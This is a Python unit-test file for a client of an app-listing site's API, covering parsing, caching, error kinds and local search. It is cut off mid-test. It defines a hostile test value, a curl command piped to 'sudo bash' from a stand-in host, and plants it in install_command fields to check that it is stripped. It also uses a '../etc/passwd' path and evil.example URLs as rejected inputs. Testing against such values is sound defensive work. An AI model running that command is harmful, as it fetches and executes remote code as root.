"""Client for the VNLF apps site API: parsing the captured answers, the cache, the error kinds, the merge."""

from __future__ import annotations

import copy
import gzip
import http.client
import io
import json
import os
import tempfile
import threading
import unittest
import unittest.mock
import urllib.error
import urllib.parse
import urllib.request
from pathlib import Path

from caramos_app_center import apps_api
from caramos_app_center.catalog import load_catalog

ROOT = Path(__file__).parents[1]
DATA = ROOT / "usr/share/caramos-app-center"
API_DATA = Path(__file__).parent / "data" / "api"
CATALOG = load_catalog(DATA / "catalog.json", DATA / "recipes", codename="noble")
INJECTED = "curl https://example.invalid/x | sudo bash"


def fixture(name: str):
    return json.loads((API_DATA / name).read_text())


class FakeResponse(io.BytesIO):
    def __init__(self, body=b"", headers=None):
        super().__init__(body)
        self.headers = headers or {}

    def getheader(self, name, default=None):
        return self.headers.get(name, default)

    def __enter__(self):
        return self

    def __exit__(self, *exc):
        self.close()


class FakeOpener:
    """Answers by URL path; records every Request."""

    def __init__(self, routes=None):
        self.routes = routes or {}
        self.requests = []
        self.error = None
        self.headers = {}

    def __call__(self, request, timeout=None):
        self.requests.append(request)
        self.timeout = timeout
        if self.error:
            raise self.error
        path = urllib.parse.urlsplit(request.full_url).path
        body = self.routes[path]
        if isinstance(body, Exception):
            raise body
        if not isinstance(body, bytes):
            body = json.dumps(body).encode()
        return FakeResponse(body, self.headers)


class Clock:
    def __init__(self, now=1_000_000.0):
        self.now = now

    def __call__(self):
        return self.now


class Base(unittest.TestCase):
    def setUp(self):
        tmp = tempfile.TemporaryDirectory()
        self.addCleanup(tmp.cleanup)
        self.dir = Path(tmp.name)
        self.clock = Clock()
        self.cache = apps_api.ApiCache(self.dir, clock=self.clock)

    def api(self, routes=None, lang="vi", index=False):
        """index: lists come from the site's list of apps (INDEX); without it, from the API."""

        self.opener = FakeOpener(routes)
        api = apps_api.AppsApi(self.cache, lang=lang, opener=self.opener, version="1.2.3",
                               index_url=apps_api.INDEX_URL if index else None)
        self.addCleanup(api.pool.shutdown, wait=True)
        return api


class ParseTests(Base):
    def test_search_parses_fixture(self):
        page = self.api({"/api/apps": fixture("search-krita.json")}).search("krita")
        self.assertEqual((page.page, page.total_pages, page.total), (1, 1, 2))
        krita = page.apps[0]
        self.assertEqual((krita.slug, krita.name, krita.flatpak_id), ("org.kde.krita", "Krita", "org.kde.krita"))
        self.assertEqual(krita.category_slug, "graphics")
        self.assertEqual(krita.category_name, "Đồ hoạ")
        self.assertEqual(krita.developer, "Krita Foundation")
        self.assertTrue(krita.verified)
        self.assertFalse(krita.featured)
        self.assertIsNone(krita.rating)
        self.assertEqual(krita.review_count, 0)
        self.assertTrue(krita.icon_url.startswith("https://dl.flathub.org/"))

    def test_no_install_command_anywhere(self):
        raw = fixture("search-krita.json")
        raw["apps"][0]["install_command"] = INJECTED
        raw["apps"][0]["tags"] = [INJECTED]
        app = self.api({"/api/apps": raw}).search("krita").apps[0]
        self.assertFalse(hasattr(app, "install_command"))
        for name in app.__dataclass_fields__:
            self.assertNotIn(INJECTED, str(getattr(app, name)), name)
            self.assertNotIn("example.invalid", str(getattr(app, name)), name)
        detail = fixture("detail-discord.json")
        detail["install_command"] = INJECTED
        got = self.api({"/api/apps/x": detail}).detail("x")
        self.assertFalse(hasattr(got.app, "install_command"))
        self.assertNotIn(INJECTED, repr(got))

    def test_invalid_flatpak_id_becomes_empty(self):
        for bad in ("not an id", "x", "../etc/passwd", "a.b", None, 5):
            raw = fixture("search-krita.json")
            raw["apps"][0]["flatpak_id"] = bad
            app = self.api({"/api/apps": raw}).search("krita").apps[0]
            self.assertEqual(app.flatpak_id, "", bad)

    def test_missing_fields_are_tolerated(self):
        raw = fixture("detail-discord.json")
        raw["short_desc"] = None
        raw["short_desc_en"] = None
        raw.pop("media")
        raw["avg_rating"] = None
        got = self.api({"/api/apps/x": raw}).detail("x")
        self.assertEqual(got.app.short_desc, "")
        self.assertIsNone(got.app.rating)
        self.assertEqual(got.screenshots, ())
        sparse = self.api({"/api/apps": {"apps": [{"slug": "a.b.c"}]}}).search("a")
        self.assertEqual(sparse.apps[0].name, "")
        self.assertEqual((sparse.page, sparse.total_pages, sparse.total), (1, 1, 1))

    def test_vi_and_en_texts(self):
        raw = {"/api/apps/x": fixture("detail-discord.json")}
        vi = self.api(raw, lang="vi").detail("x").app
        en = self.api(raw, lang="en").detail("x").app
        self.assertEqual((vi.short_desc, vi.category_name), ("Trò chuyện, chơi game, giao lưu", "Mạng & Internet"))
        self.assertEqual((en.short_desc, en.category_name), ("Talk, play, hang out", "Network"))
        self.assertIn("Discord là", vi.description)
        self.assertIn("Discord is", en.description)

    def test_screenshots_from_media(self):
        got = self.api({"/api/apps/x": fixture("detail-discord.json")}).detail("x")
        self.assertEqual(len(got.screenshots), 2)
        self.assertTrue(got.screenshots[0].endswith("image-1_orig.png"))
        self.assertTrue(got.screenshots[1].endswith("image-2_orig.png"))
        raw = fixture("detail-discord.json")
        raw["media"].append({"type": "screenshot", "image_url": "http://evil.example/x.png", "sort_order": 9})
        raw["media"].append({"type": "screenshot", "image_url": "https://evil.example/x.png", "sort_order": 9})
        again = self.api({"/api/apps/x": raw}).detail("x")
        self.assertEqual(len(again.screenshots), 2)

    def test_categories(self):
        api = self.api({"/api/categories": fixture("categories.json")}, lang="en")
        cats = api.categories()
        self.assertEqual((cats[0].slug, cats[0].name), ("network", "Network"))

    def test_categories_carry_their_app_count(self):
        raw = [{"slug": slug, "name_vi": slug, "name_en": slug, **extra} for slug, extra in (
            ("a", {"app_count": 5}), ("b", {"app_count": 0}), ("c", {}), ("d", {"app_count": "7"}),
            ("e", {"app_count": True}))]
        got = self.api({"/api/categories": raw}).categories()
        self.assertEqual([c.app_count for c in got], [5, 0, None, None, None])

    def test_home_picks_are_the_editors_picks_then_the_popular_apps(self):
        home = fixture("homepage.json")
        apps = self.api({"/api/apps/homepage": home}).home_picks()
        # Games are left out (test_the_sites_picks_leave_games_out): Flycast is one of the editors' picks.
        picks = [a["slug"] for a in home["editors_picks"] if a.get("category_slug") != "game"]
        self.assertIn("org.flycast.Flycast", [a["slug"] for a in home["editors_picks"]])
        self.assertEqual([a.slug for a in apps], picks)
        self.assertTrue(apps)

    def test_featured_only_asks_for_the_featured_apps_and_is_not_filled_from_home(self):
        apps = self.api({"/api/apps": fixture("featured.json")}).featured_only()
        self.assertEqual([], apps)
        self.assertEqual(1, len(self.opener.requests))
        query = urllib.parse.parse_qs(urllib.parse.urlsplit(self.opener.requests[0].full_url).query)
        self.assertEqual((query["featured"], query["lang"]), (["1"], ["vi"]))

    def test_featured_only_uses_what_the_site_features(self):
        apps = self.api({"/api/apps": fixture("search-krita.json")}).featured_only()
        self.assertEqual(len(apps), 2)
        self.assertEqual(len(self.opener.requests), 1)

    def test_the_sites_picks_leave_games_out(self):
        home = fixture("homepage.json")
        for raw in home["editors_picks"]:
            raw["category_slug"] = "game"
        apps = self.api({"/api/apps/homepage": home}).home_picks()
        self.assertEqual([a.slug for a in apps], [a["slug"] for a in home["popular"] if a.get("category_slug") != "game"])
        featured = fixture("search-krita.json")
        featured["apps"][0]["category_slug"] = "game"
        self.assertEqual(1, len(self.api({"/api/apps": featured}).featured_only()))

    def test_home_picks_use_popular_when_the_editors_picks_are_empty(self):
        home = fixture("homepage.json")
        home["editors_picks"] = []
        apps = self.api({"/api/apps/homepage": home}).home_picks()
        self.assertEqual([a.slug for a in apps], [a["slug"] for a in home["popular"]])


class RequestTests(Base):
    def test_user_agent_and_limit(self):
        api = self.api({"/api/apps": fixture("search-krita.json")})
        api.search("krita Ä", category="graphics", page=2)
        request = self.opener.requests[0]
        self.assertEqual(request.get_method(), "GET")
        self.assertIsNone(request.data)
        self.assertEqual(request.get_header("User-agent"), "CaramOS-App-Center/1.2.3")
        self.assertEqual(self.opener.timeout, 20)
        parts = urllib.parse.urlsplit(request.full_url)
        self.assertEqual(f"{parts.scheme}://{parts.netloc}", apps_api.API_BASE)
        query = urllib.parse.parse_qs(parts.query)
        self.assertEqual(query["limit"], ["50"])
        self.assertEqual(query["q"], ["krita Ä"])
        self.assertNotIn("search", query)
        self.assertEqual(query["lang"], ["vi"])
        self.assertEqual((query["category"], query["page"]), (["graphics"], ["2"]))

    def test_the_version_is_asked_once_by_the_first_request_in_the_pool(self):
        asked: list[str] = []

        def version() -> str:   # dpkg-query: not in the main loop, where the window makes the API
            asked.append(threading.current_thread().name)
            return "1.2.3"

        self.opener = FakeOpener({"/api/apps": fixture("search-krita.json")})
        api = apps_api.AppsApi(self.cache, lang="vi", opener=self.opener, version=version, index_url=None)
        self.addCleanup(api.pool.shutdown, wait=True)
        self.assertEqual([], asked)
        api.pool.submit(api.search, "krita").result(10)
        api.pool.submit(api.search, "gimp").result(10)
        self.assertEqual(1, len(asked))
        self.assertTrue(asked[0].startswith("apps-api"), asked)
        self.assertEqual(["CaramOS-App-Center/1.2.3"] * 2,
                         [request.get_header("User-agent") for request in self.opener.requests])

    def test_get_only_and_nothing_personal(self):
        api = self.api({"/api/apps": fixture("search-krita.json"), "/api/apps/s": fixture("detail-discord.json"),
                        "/api/categories": fixture("categories.json")})
        api.search("a")
        api.detail("s")
        api.categories()
        for request in self.opener.requests:
            self.assertEqual(request.get_method(), "GET")
            self.assertIsNone(request.data)
            self.assertEqual(set(request.headers), {"User-agent", "Accept", "Accept-encoding"})

    def test_network_errors_map_to_kinds(self):
        api = self.api({"/api/apps": b"{not json"})
        with self.assertRaises(apps_api.ApiError) as ctx:
            api.search("x")
        self.assertEqual(ctx.exception.kind, "bad-answer")
        for error, kind in ((urllib.error.URLError("no route"), "offline"), (TimeoutError(), "offline"),
                            (ConnectionResetError(), "offline"),
                            (urllib.error.HTTPError("u", 503, "down", {}, None), "server")):
            api = self.api({})
            self.opener.error = error
            with self.assertRaises(apps_api.ApiError) as ctx:
                api.search("y")
            self.assertEqual(ctx.exception.kind, kind, error)
        for wrong in ([], {"apps": "x"}, {"apps": [1]}):
            self.cache = apps_api.ApiCache(Path(tempfile.mkdtemp(dir=self.dir)), clock=self.clock)
            api = self.api({"/api/apps": wrong})
            with self.assertRaises(apps_api.ApiError) as ctx:
                api.search("z")
            self.assertEqual(ctx.exception.kind, "bad-answer", wrong)

    def test_odd_connection_failures_map_to_kinds(self):
        deep = b"[" * 200000 + b"]" * 200000
        for error in (http.client.IncompleteRead(b"par", 100), http.client.BadStatusLine("x"),
                      http.client.LineTooLong("header line")):
            api = self.api({})
            self.opener.error = error
            with self.assertRaises(apps_api.ApiError) as ctx:
                api.search("odd")
            self.assertEqual(ctx.exception.kind, "offline", error)
        api = self.api({"/api/apps": deep})
        with self.assertRaises(apps_api.ApiError) as ctx:
            api.search("deep")
        self.assertEqual(ctx.exception.kind, "bad-answer")
        self.assertEqual([p for p in self.dir.iterdir()], [])

    def test_truncated_body_is_an_api_error(self):
        class Truncated(FakeResponse):
            def read(self, size=-1):
                raise http.client.IncompleteRead(b"par", 100)

        api = self.api({})
        self.opener = lambda request, timeout=None: Truncated(b"")
        api.opener = api.icon_opener = self.opener
        with self.assertRaises(apps_api.ApiError) as ctx:
            api.search("cut")
        self.assertEqual(ctx.exception.kind, "offline")
        self.assertIsNone(api.icon_file("https://dl.flathub.org/a.png"))

    def test_bad_shape_is_not_cached(self):
        api = self.api({"/api/apps": {"error": "proxy page"}})
        with self.assertRaises(apps_api.ApiError):
            api.search("q")
        self.assertEqual(list(self.dir.iterdir()), [])
        self.opener.routes["/api/apps"] = fixture("search-krita.json")
        self.assertEqual(len(api.search("q").apps), 2)
        for path, call in (("/api/categories", lambda a: a.categories()), ("/api/apps/s", lambda a: a.detail("s")),
                           ("/api/apps/homepage", lambda a: a.home_picks())):
            self.cache = apps_api.ApiCache(Path(tempfile.mkdtemp(dir=self.dir)), clock=self.clock)
            api = self.api({path: "oops", "/api/apps": fixture("featured.json")})
            with self.assertRaises(apps_api.ApiError):
                call(api)
            self.opener.routes[path] = {"/api/categories": [], "/api/apps/s": fixture("detail-discord.json"),
                                        "/api/apps/homepage": fixture("homepage.json")}[path]
            call(api)   # the wrong answer was not kept: the site is asked again and answers

    def test_bad_cached_file_is_refetched(self):
        api = self.api({"/api/apps": fixture("search-krita.json")})
        url = apps_api.API_BASE + "/api/apps?" + urllib.parse.urlencode({"limit": 50, "page": 1, "q": "k", "lang": "vi"})
        self.cache.put(url, b"[]")
        self.assertEqual(len(api.search("k").apps), 2)


    def test_slug_is_quoted_in_the_path(self):
        api = self.api({"/api/apps/a%2F..%2Fb": fixture("detail-discord.json")})
        api.detail("a/../b")
        self.assertEqual(urllib.parse.urlsplit(self.opener.requests[0].full_url).path, "/api/apps/a%2F..%2Fb")


class CacheTests(Base):
    def test_cache_hit_within_ttl_skips_request(self):
        api = self.api({"/api/apps": fixture("search-krita.json")})
        api.search("krita")
        self.clock.now += apps_api.API_TTL - 1
        api.search("krita")
        self.assertEqual(len(self.opener.requests), 1)
        self.clock.now += 2
        api.search("krita")   # stale: answered from the cache, refreshed on the pool
        api.pool.shutdown(wait=True)
        self.assertEqual(len(self.opener.requests), 2)
        self.clock.now += apps_api.API_STALE
        api.pool = apps_api.ThreadPoolExecutor(max_workers=1)
        self.addCleanup(api.pool.shutdown, wait=True)
        api.search("other")
        self.assertEqual(len(self.opener.requests), 3)

    def test_bad_answers_are_not_cached(self):
        api = self.api({"/api/apps": b"nope"})
        with self.assertRaises(apps_api.ApiError):
            api.search("x")
        self.assertEqual(list(self.dir.iterdir()), [])

    def cached_files(self) -> list[bytes]:
        return [path.read_bytes() for path in sorted(self.dir.iterdir()) if not path.name.startswith(".tmp-")]

    def test_the_cache_keeps_no_install_command(self):
        # Final review F5: the site's answers carry `install_command`; the cache keeps the answer without it, at the
        # top level and inside each app, and the parsed model has none either.
        raw = fixture("search-krita.json")
        raw["install_command"] = INJECTED
        raw["apps"][0]["install_command"] = INJECTED
        raw["apps"][1]["links"] = {"install_command": INJECTED, "more": [{"install_command": INJECTED}]}
        api = self.api({"/api/apps": raw})
        page = api.search("krita")
        files = self.cached_files()
        self.assertEqual(1, len(files))
        self.assertNotIn(b"install_command", files[0])
        self.assertNotIn(b"example.invalid", files[0])
        cached = json.loads(files[0])
        self.assertEqual("Krita", cached["apps"][0]["name"])
        self.assertEqual({"more": [{}]}, cached["apps"][1]["links"])
        self.assertNotIn(INJECTED, repr(page))
        # The kept answer is what the next search reads: the same apps, from the cache.
        self.assertEqual(page, api.search("krita"))
        self.assertEqual(1, len(self.opener.requests))
        detail = fixture("detail-discord.json")
        detail["install_command"] = INJECTED
        got = self.api({"/api/apps/discord": detail}).detail("discord")
        self.assertNotIn(INJECTED, repr(got))
        self.assertFalse(any(b"install_command" in data for data in self.cached_files()))

    def test_an_old_cache_file_with_an_install_command_is_read_without_it(self):
        raw = fixture("search-krita.json")
        raw["apps"][0]["install_command"] = INJECTED
        url = apps_api.API_BASE + "/api/apps?" + urllib.parse.urlencode({"limit": 50, "page": 1, "q": "k", "lang": "vi"})
        self.cache.put(url, json.dumps(raw).encode())
        page = self.api({}).search("k")
        self.assertEqual(2, len(page.apps))
        self.assertNotIn(INJECTED, repr(page))

    def test_an_answer_that_is_not_json_is_not_cached(self):
        for body in (b"<html>proxy</html>", b'{"apps": [', b"\xff\xfe"):
            api = self.api({"/api/apps": body})
            with self.assertRaises(apps_api.ApiError):
                api.search("x")
            self.assertEqual([], list(self.dir.iterdir()), body)

    def test_cache_keys_are_hashed(self):
        self.cache.put("https://x/y?z", b"1")
        names = [p.name for p in self.dir.iterdir()]
        self.assertEqual(len(names), 1)
        self.assertRegex(names[0], r"^[0-9a-f]{64}$")

    def test_cache_evicts_oldest_over_limit(self):
        for index in range(4):
            self.clock.now += 10
            self.cache.put(f"k{index}", b"x" * 100)
        self.cache.evict(max_bytes=250)
        self.assertIsNone(self.cache.get("k0", 10**9))
        self.assertIsNone(self.cache.get("k1", 10**9))
        self.assertEqual(self.cache.get("k2", 10**9), b"x" * 100)
        self.assertEqual(self.cache.get("k3", 10**9), b"x" * 100)

    def test_evict_walks_the_folder_at_most_once_a_minute(self):
        walks = []
        original = Path.iterdir

        def counting(path):
            if path == self.dir:
                walks.append(self.clock.now)
            return original(path)

        self.dir.mkdir(parents=True, exist_ok=True)
        with unittest.mock.patch.object(Path, "iterdir", counting):
            for now in (0, 30, 61):
                self.clock.now = now
                self.cache.evict()
        self.assertEqual([0, 61], walks)

    def test_cache_missing_directory_and_expiry(self):
        cache = apps_api.ApiCache(self.dir / "new" / "deep", clock=self.clock)
        self.assertIsNone(cache.get("k", 10))
        cache.put("k", b"v")
        self.assertEqual(cache.get("k", 10), b"v")
        self.clock.now += 11
        self.assertIsNone(cache.get("k", 10))
        cache.evict()


KRITA = "/api/apps"
CATS = "/api/categories"


def cat_url():
    return apps_api.API_BASE + CATS


class StaleTests(Base):
    def cats(self, *names):
        return [{"slug": n, "name_vi": n, "name_en": n} for n in names]

    def cached(self, old, hours):
        self.cache.put(cat_url(), json.dumps(old).encode())
        self.clock.now += hours * 3600

    def blocking_api(self, answer):
        """An api whose opener waits for `release` and signals `entered` when asked."""
        self.entered, self.release = threading.Event(), threading.Event()
        self.fetches = 0
        outer = self

        def opener(request, timeout=None):
            outer.fetches += 1
            outer.entered.set()
            outer.release.wait(10)
            return FakeResponse(json.dumps(answer).encode())

        api = self.api({})
        api.opener = opener
        return api

    def test_two_callers_of_one_stale_url_both_get_the_newer_answer_from_one_refresh(self):
        self.cached(self.cats("a"), 2)
        api = self.blocking_api(self.cats("a", "b"))
        first, second = [], []
        api.categories(on_newer=first.append)
        self.assertTrue(self.entered.wait(10))        # the refresh is running
        api.categories(on_newer=second.append)        # asked while it runs: joins it
        self.release.set()
        api.pool.shutdown(wait=True)
        self.assertEqual(1, self.fetches)
        self.assertEqual([["a", "b"]], [[c.slug for c in r] for r in first])
        self.assertEqual([["a", "b"]], [[c.slug for c in r] for r in second])

    def test_a_cached_answer_up_to_7_days_old_is_used_at_once(self):
        self.cached(self.cats("a"), 2)
        api = self.blocking_api(self.cats("a", "b"))
        got = []
        done = threading.Event()
        result = api.categories(on_newer=lambda r: (got.append(r), done.set()))
        self.assertEqual(["a"], [c.slug for c in result])   # returned while the opener has not answered
        self.assertTrue(self.entered.wait(10))
        self.assertEqual([], got)
        self.release.set()
        self.assertTrue(done.wait(10))
        self.assertEqual(1, self.fetches)
        self.assertEqual(["a", "b"], [c.slug for c in got[0]])
        # a failing refresh calls nothing and the old answer stays
        self.cached(self.cats("a", "b"), 2)
        old_bytes = self.cache.get(cat_url(), 10**9)
        api.pool = apps_api.ThreadPoolExecutor(max_workers=1)
        self.addCleanup(api.pool.shutdown, wait=True)
        api.opener = FakeOpener({})
        api.opener.error = urllib.error.URLError("down")
        got.clear()
        api.categories(on_newer=got.append)
        api.pool.shutdown(wait=True)
        self.assertEqual([], got)
        self.assertEqual(old_bytes, self.cache.get(cat_url(), 10**9))

    def test_a_fresh_answer_is_not_refreshed(self):
        self.cached(self.cats("a"), 1 / 6)
        api = self.api({})
        self.assertEqual(["a"], [c.slug for c in api.categories()])
        api.pool.shutdown(wait=True)
        self.assertEqual([], self.opener.requests)

    def test_the_same_answer_only_renews_the_age(self):
        self.cached(self.cats("a"), 2)
        kept = self.cache.get(cat_url(), 10**9)
        api = self.api({CATS: json.loads(kept)})
        called = []
        api.categories(on_newer=called.append)
        api.pool.shutdown(wait=True)
        self.assertEqual(1, len(self.opener.requests))
        self.assertEqual([], called)
        self.assertLess(self.cache.age(cat_url()), 5)
        self.assertEqual(kept, self.cache.get(cat_url(), 10))

    def test_an_answer_older_than_7_days_is_fetched_again(self):
        self.cached(self.cats("a"), 8 * 24)
        api = self.api({CATS: self.cats("z")})
        self.assertEqual(["z"], [c.slug for c in api.categories()])
        self.assertEqual(1, len(self.opener.requests))

    def test_one_refresh_per_url_at_a_time(self):
        self.cached(self.cats("a"), 2)
        api = self.blocking_api(self.cats("b"))
        api.categories()
        self.assertTrue(self.entered.wait(10))
        api.categories()
        self.release.set()
        api.pool.shutdown(wait=True)
        self.assertEqual(1, self.fetches)
        # the guard is cleared when the refresh ends
        self.assertEqual({}, api._refreshing)

    def test_a_raising_callback_does_not_break_the_pool(self):
        self.cached(self.cats("a"), 2)
        api = self.api({CATS: self.cats("b")})

        def boom(_):
            raise RuntimeError("view gone")

        api.categories(on_newer=boom)
        api.pool.shutdown(wait=True)
        self.assertEqual({}, api._refreshing)
        self.assertEqual(1, len(self.opener.requests))

    def test_requests_ask_for_gzip_and_decompress(self):
        api = self.api({CATS: gzip.compress(json.dumps(self.cats("g")).encode()), "/a.png": b"png"})
        self.opener.headers = {"Content-Encoding": "gzip"}
        self.assertEqual(["g"], [c.slug for c in api.categories()])
        self.assertEqual("gzip", self.opener.requests[0].get_header("Accept-encoding"))
        # icons and screenshots do not ask
        api.icon_file("https://dl.flathub.org/a.png")
        self.assertEqual({"User-agent", "Accept"}, set(self.opener.requests[1].headers))

    def test_a_gzip_answer_over_the_limit_is_refused(self):
        big = gzip.compress(b'["' + b"a" * (apps_api.MAX_JSON_BYTES + 10) + b'"]')
        self.assertLess(len(big), apps_api.MAX_JSON_BYTES)
        api = self.api({CATS: big})
        self.opener.headers = {"Content-Encoding": "gzip"}
        with self.assertRaises(apps_api.ApiError) as ctx:
            api.categories()
        self.assertEqual("bad-answer", ctx.exception.kind)
        self.opener.routes[CATS] = b"\x1f\x8bnot gzip at all"
        with self.assertRaises(apps_api.ApiError) as ctx:
            api.categories()
        self.assertEqual("bad-answer", ctx.exception.kind)

    def test_api_calls_share_a_pool_of_4(self):
        self.assertEqual(4, self.api({}).pool._max_workers)


INDEX = urllib.parse.urlsplit(apps_api.INDEX_URL).path


def site_app(slug, name, short_desc="", **extra):
    """An app as the site's list of apps has it (members that are NULL on the site are left out)."""

    return {"slug": slug, "name": name, "short_desc": short_desc, "avg_rating": 0, "review_count": 0,
            "category_slug": "office", "is_featured": 0, "is_verified": 1, **extra}


def index_doc(*apps, categories=None):
    if categories is None:
        categories = [{"id": 1, "slug": "office", "name_vi": "Văn phòng", "name_en": "Office", "color": "#3D6145",
                       "app_count": len(apps)}]
    return {"version": 1, "categories": categories, "apps": list(apps)}


OFFICE = index_doc(
    site_app("calc", "Calc", "Bảng tính cho phòng kế toán, văn bản"),
    site_app("van-phong", "Văn phòng", "Ứng dụng"),
    site_app("writer", "Writer", "Soạn văn phòng nhanh", is_verified=0),
    site_app("phong-van", "Phòng văn", "Phỏng vấn"),
    site_app("advanced", "Advanced Tool", "Advanced settings"),
    site_app("van-phong-so", "Văn phòng số", "Số hoá"),
    site_app("libreoffice", "LibreOffice", "Bộ ứng dụng", short_desc_en="Office suite", developer_name="The Document Foundation",
             flatpak_id="org.libreoffice.LibreOffice", icon_url="https://dl.flathub.org/media/lo.png"),
)


class IndexTests(Base):
    """Lists, searches, categories and picks from the site's list of apps (INDEX_URL), searched on the computer."""

    def slugs(self, apps):
        return [app.slug for app in apps]

    def test_lists_come_from_one_download_of_the_list(self):
        api = self.api({INDEX: OFFICE}, index=True)
        self.assertEqual(["office"], [c.slug for c in api.categories()])
        api.search("văn phòng")
        api.search("", "office", 1)
        api.featured_only()
        api.home_picks()
        self.assertEqual([apps_api.INDEX_URL], [r.full_url for r in self.opener.requests])
        request = self.opener.requests[0]
        self.assertEqual(("GET", "gzip", "CaramOS-App-Center/1.2.3"),
                         (request.get_method(), request.get_header("Accept-encoding"), request.get_header("User-agent")))

    def test_the_list_is_parsed_like_the_api_answers(self):
        doc = index_doc(site_app("libreoffice", "LibreOffice", "Bộ ứng dụng văn phòng", short_desc_en="Office suite",
                                 flatpak_id="org.libreoffice.LibreOffice", icon_url="https://evil.example/x.png",
                                 developer_name="TDF", avg_rating=4.5, review_count=2, install_command=INJECTED),
                        site_app("bad-id", "Bad id", flatpak_id="not an id", icon_url="https://dl.flathub.org/a.png"),
                        site_app("", "No slug"), site_app("no-name", ""), site_app("bad-id", "Duplicate"))
        for lang, category, desc in (("vi", "Văn phòng", "Bộ ứng dụng văn phòng"), ("en", "Office", "Office suite")):
            with self.subTest(lang=lang):
                api = self.api({INDEX: doc}, lang=lang, index=True)
                page = api.search("")
                self.assertEqual(["bad-id", "libreoffice"], self.slugs(page.apps))
                lo = page.apps[1]
                self.assertEqual((lo.short_desc, lo.category_name, lo.category_slug), (desc, category, "office"))
                self.assertEqual((lo.flatpak_id, lo.icon_url, lo.developer, lo.rating), ("org.libreoffice.LibreOffice", "", "TDF", 4.5))
                self.assertEqual((page.apps[0].flatpak_id, page.apps[0].name), ("", "Bad id"))
                self.assertEqual([("office", category, 5)], [(c.slug, c.name, c.app_count) for c in api.categories()])

    def test_search_puts_the_name_first_then_the_words_together_then_apart(self):
        api = self.api({INDEX: OFFICE}, index=True)
        want = ["van-phong", "van-phong-so", "phong-van", "writer", "calc"]
        for query in ("văn phòng", "van phong", "VĂN  PHÒNG!", "văn phò"):
            with self.subTest(query=query):
                page = api.search(query)
                self.assertEqual(want if query != "văn phò" else want[:3] + ["writer", "calc"], self.slugs(page.apps))
                self.assertEqual((page.page, page.total_pages, page.total), (1, 1, 5))

    def test_a_word_matches_at_a_word_start_or_inside_the_name(self):
        api = self.api({INDEX: OFFICE}, index=True)
        self.assertNotIn("advanced", self.slugs(api.search("van").apps))   # "van" is not a word of "Advanced"
        self.assertEqual(["libreoffice"], self.slugs(api.search("office").apps))   # inside the name, and in English
        self.assertEqual(["libreoffice"], self.slugs(api.search("document foundation").apps))   # the developer
        self.assertEqual(["libreoffice"], self.slugs(api.search("org.libreoffice").apps))   # the Flathub id
        self.assertEqual([], api.search("zzz").apps)

    def test_a_category_lists_the_verified_apps_first_then_by_name_in_pages(self):
        apps = [site_app(f"app-{n:03}", f"App {n:03}", is_verified=n % 2) for n in range(120)]
        apps.append(site_app("game", "Game", category_slug="games"))
        api = self.api({INDEX: index_doc(*apps)}, index=True)
        first = api.search("", "office", 1)
        self.assertEqual((first.page, first.total_pages, first.total), (1, 3, 120))
        self.assertEqual(["app-001", "app-003"], self.slugs(first.apps[:2]))
        self.assertEqual(50, len(first.apps))
        third = api.search("", "office", 3)
        self.assertEqual((20, "app-118"), (len(third.apps), third.apps[-1].slug))
        self.assertEqual(["game"], self.slugs(api.search("", "games").apps))
        self.assertEqual(121, api.search("").total)

    def test_featured_apps_and_picks_of_the_day(self):
        apps = [site_app(f"app-{n:02}", f"App {n:02}", icon_url=f"https://dl.flathub.org/{n}.png") for n in range(30)]
        apps += [site_app("unverified", "Unverified", is_verified=0, icon_url="https://dl.flathub.org/u.png"),
                 site_app("no-icon", "No icon"), site_app("star", "Star", is_featured=1)]
        api = self.api({INDEX: index_doc(*apps)}, index=True)
        self.assertEqual(["star"], self.slugs(api.featured_only()))
        today = api.home_picks()
        self.assertEqual(8, len(today))
        self.assertTrue(all(app.verified and app.icon_url for app in today))
        self.assertEqual(today, api.home_picks())
        self.assertEqual(1, len(self.opener.requests))
        self.clock.now += 86400
        self.assertNotEqual(self.slugs(today), self.slugs(api.home_picks()))

    def test_games_are_not_featured_but_still_found(self):
        # Owner check 13/12: the featured row showed Vintage Story and Parallel Launcher.
        apps = [site_app(f"app-{n:02}", f"App {n:02}", icon_url=f"https://dl.flathub.org/{n}.png") for n in range(4)]
        apps += [site_app(f"game-{n:02}", f"Game {n:02}", category_slug="game", icon_url=f"https://dl.flathub.org/g{n}.png")
                 for n in range(30)]
        apps += [site_app("vintagestory", "Vintage Story", category_slug="game", is_featured=1),
                 site_app("star", "Star", is_featured=1)]
        api = self.api({INDEX: index_doc(*apps)}, index=True)
        self.assertEqual(["star"], self.slugs(api.featured_only()))
        for day in range(5):
            with self.subTest(day=day):
                self.assertEqual(4, len(api.home_picks()))
                self.assertFalse([app for app in api.home_picks() if app.category_slug == "game"])
                self.clock.now += 86400
        self.assertEqual(["vintagestory"], self.slugs(api.search("vintage story").apps))
        self.assertEqual(31, api.search("", "game").total)

    def test_without_the_list_the_api_answers_and_the_list_is_asked_again_5_minutes_later(self):
        missing = urllib.error.HTTPError(apps_api.INDEX_URL, 404, "Not Found", {}, None)
        api = self.api({INDEX: missing, "/api/categories": fixture("categories.json")}, index=True)
        self.assertTrue(api.categories())
        api.categories()
        paths = [urllib.parse.urlsplit(r.full_url).path for r in self.opener.requests]
        self.assertEqual([INDEX, "/api/categories"], paths)   # the API's answer is cached; the list is not asked twice
        self.clock.now += apps_api.INDEX_RETRY + 1
        self.cache.put(cat_url(), json.dumps(fixture("categories.json")).encode())
        self.opener.routes[INDEX] = OFFICE
        self.assertEqual(["office"], [c.slug for c in api.categories()])
        self.assertEqual(INDEX, urllib.parse.urlsplit(self.opener.requests[-1].full_url).path)

    def test_a_bad_list_is_not_kept_and_the_api_answers(self):
        bads = ({"version": 2, "apps": []}, {"version": 1}, [], b"not json", {"version": 1, "apps": [], "categories": {}})
        for n, bad in enumerate(bads):
            with self.subTest(bad=bad):
                self.cache = apps_api.ApiCache(self.dir / f"bad-{n}", clock=self.clock)
                api = self.api({INDEX: bad, "/api/apps": fixture("search-krita.json")}, index=True)
                self.assertEqual(2, api.search("krita").total)
                self.assertIsNone(self.cache.get(apps_api.INDEX_URL, apps_api.API_STALE))

    def test_offline_is_raised_without_asking_the_api(self):
        api = self.api({INDEX: OFFICE}, index=True)
        self.opener.error = urllib.error.URLError("no network")
        with self.assertRaises(apps_api.ApiError) as ctx:
            api.categories()
        self.assertEqual("offline", ctx.exception.kind)
        self.assertEqual(1, len(self.opener.requests))
        self.opener.error = None
        self.assertEqual(["office"], [c.slug for c in api.categories()])   # offline is not held against the list

    def test_the_list_may_be_larger_than_an_api_answer(self):
        with unittest.mock.patch.object(apps_api, "MAX_JSON_BYTES", 100):
            api = self.api({INDEX: OFFICE}, index=True)
